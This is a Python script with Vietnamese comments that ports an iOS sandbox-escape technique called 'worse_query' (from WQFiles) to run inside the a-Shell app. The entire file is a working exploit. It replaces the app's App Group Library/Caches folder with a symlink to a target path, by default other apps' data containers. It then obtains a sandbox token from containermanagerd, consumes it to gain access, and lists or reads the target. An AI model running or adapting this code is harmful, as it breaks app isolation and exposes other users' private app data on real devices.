#!/usr/bin/env python3
# wqfiles_port.py — port worse_query từ WQFiles sang Python, chạy trong a-Shell
import ctypes, os, sys, plistlib, shutil

def dlopen_first(candidates, name):
    errors = []
    for p in candidates:
        try:
            lib = ctypes.CDLL(p)
            print(f"[+] Đã nạp {name}: {p}")
            return lib, p
        except OSError as e:
            errors.append(f"  {p}: {e}")
    print(f"[!] Không nạp được {name}. Đã thử:")
    for e in errors:
        print(e)
    raise RuntimeError(f"dlopen failed: {name}")

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
    print(f"=== WQFiles port (worse_query) ===")
    print(f"target: {target}")
    print(f"pid:    {os.getpid()}")

    # 1. Nạp dylib — không dùng os.path.exists
    cm, _ = dlopen_first([
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/usr/lib/libsystem_containermanager.dylib",
        "libsystem_containermanager.dylib",
    ], "libsystem_containermanager")

    sb, _ = dlopen_first([
        "/usr/lib/system/libsystem_sandbox.dylib",
        "/usr/lib/libsystem_sandbox.dylib",
        "libsystem_sandbox.dylib",
    ], "libsystem_sandbox")

    cf, _ = dlopen_first([
        "/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation",
    ], "CoreFoundation")

    # 2. Kiểm tra symbol containermanager
    need = ["container_query_create", "container_query_set_class",
            "container_query_set_group_identifiers", "container_query_set_part",
            "container_query_get_single_result", "container_query_free",
            "container_query_result_get_sandbox_token"]
    missing = [s for s in need if not hasattr(cm, s)]
    if missing:
        print(f"[!] Thiếu symbol: {missing}")
        sys.exit(2)

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_set_part.restype = None
    cm.container_query_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_query_result_get_sandbox_token.restype = ctypes.c_char_p
    cm.container_query_result_get_sandbox_token.argtypes = [ctypes.c_void_p]

    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # 3. CoreFoundation helpers
    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFArrayCreate.restype = ctypes.c_void_p
    cf.CFArrayCreate.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), ctypes.c_long, ctypes.c_void_p]
    callbacks_addr = ctypes.addressof(ctypes.c_char.in_dll(cf, "kCFTypeArrayCallBacks"))

    def cfarray_from_string(s):
        cfstr = cf.CFStringCreateWithCString(None, s.encode(), kCFStringEncodingUTF8)
        arr = (ctypes.c_void_p * 1)(cfstr)
        return cf.CFArrayCreate(None, arr, 1, callbacks_addr)

    # 4. Lấy container nhóm qua Foundation NSFileManager
    def group_container_via_foundation(group_id):
        try:
            objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
        except OSError as e:
            print(f"[!] Không nạp libobjc: {e}")
            return None
        objc.objc_getClass.restype = ctypes.c_void_p
        objc.objc_getClass.argtypes = [ctypes.c_char_p]
        objc.sel_registerName.restype = ctypes.c_void_p
        objc.sel_registerName.argtypes = [ctypes.c_char_p]

        cls = objc.objc_getClass(b"NSFileManager")
        sel_dm = objc.sel_registerName(b"defaultManager")
        msg_dm = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(objc.objc_msgSend)
        fm = msg_dm(cls, sel_dm)
        if not fm:
            return None

        cfstr = cf.CFStringCreateWithCString(None, group_id.encode(), kCFStringEncodingUTF8)
        sel_c = objc.sel_registerName(b"containerURLForSecurityApplicationGroupIdentifier:")
        msg_c = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(objc.objc_msgSend)
        url = msg_c(fm, sel_c, cfstr)
        if not url:
            return None

        sel_p = objc.sel_registerName(b"path")
        msg_p = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(objc.objc_msgSend)
        nsstr = msg_p(url, sel_p)
        if not nsstr:
            return None

        sel_u = objc.sel_registerName(b"UTF8String")
        msg_u = ctypes.CFUNCTYPE(ctypes.c_char_p, ctypes.c_void_p, ctypes.c_void_p)(objc.objc_msgSend)
        cpath = msg_u(nsstr, sel_u)
        return cpath.decode() if cpath else None

    # 5. Tìm group id và container
    candidates = [
        os.environ.get("WQFILES_GROUP"),
        "group.AsheKube.a-Shell",
        "group.AsheKube.app.a-Shell",
        "group.app.a-Shell",
        "group.a-Shell",
    ]
    group_id = None
    group_container = None
    for gid in [c for c in candidates if c]:
        p = group_container_via_foundation(gid)
        print(f"[*] thử group {gid}: {p}")
        if p:
            group_id = gid
            group_container = p
            break

    if not group_container:
        print("[!] Không lấy được App Group container. Tiến trình này không có App Group entitlement hoặc group id sai.")
        sys.exit(3)

    print(f"[+] group_id: {group_id}")
    print(f"[+] group_container: {group_container}")

    # 6. worse_query: xóa Library/Caches -> symlink target
    caches = os.path.join(group_container, "Library", "Caches")
    print(f"[*] caches: {caches}")
    try:
        if os.path.islink(caches) or os.path.exists(caches):
            if os.path.isdir(caches) and not os.path.islink(caches):
                shutil.rmtree(caches)
            else:
                os.unlink(caches)
        os.symlink(target, caches)
        print(f"[+] symlink: {caches} -> {target}")
    except Exception as e:
        print(f"[!] Không thay được Library/Caches: {e}")
        sys.exit(4)

    # 7. Gọi containermanagerd
    query = cm.container_query_create()
    if not query:
        print("[!] container_query_create() = NULL")
        sys.exit(5)

    try:
        cfarr = cfarray_from_string(group_id)
        cm.container_query_set_class(query, 7)          # appGroup
        cm.container_query_set_group_identifiers(query, cfarr)
        cm.container_query_set_part(query, 3)           # Library/Caches
        result = cm.container_query_get_single_result(query)
        if not result:
            print("[!] container_query_get_single_result() = NULL")
            sys.exit(6)
        token = cm.container_query_result_get_sandbox_token(result)
        if not token:
            print("[!] Không lấy được sandbox token")
            sys.exit(7)
        print(f"[+] token: {token[:40]!r}...")
        handle = sb.sandbox_extension_consume(token)
        print(f"[+] handle: {handle}")
        if handle < 0:
            print("[!] sandbox_extension_consume thất bại")
            sys.exit(8)
    finally:
        cm.container_query_free(query)

    # 8. Kiểm tra đọc ghi thực tế
    print(f"\n[*] Kiểm tra truy cập: {target}")
    if not os.path.exists(target):
        print("[!] Đường dẫn không tồn tại")
        sys.exit(9)
    try:
        if os.path.isdir(target):
            items = os.listdir(target)
            print(f"[+] liệt kê được {len(items)} mục: {items[:5]}")
        else:
            with open(target, "rb") as f:
                print(f"[+] đọc được {len(f.read(64))} bytes")
    except PermissionError as e:
        print(f"[!] Vẫn bị từ chối đọc: {e}")
        sys.exit(10)

    print("\n[+] XONG: truy cập được sandbox mục tiêu")

if __name__ == "__main__":
    main()
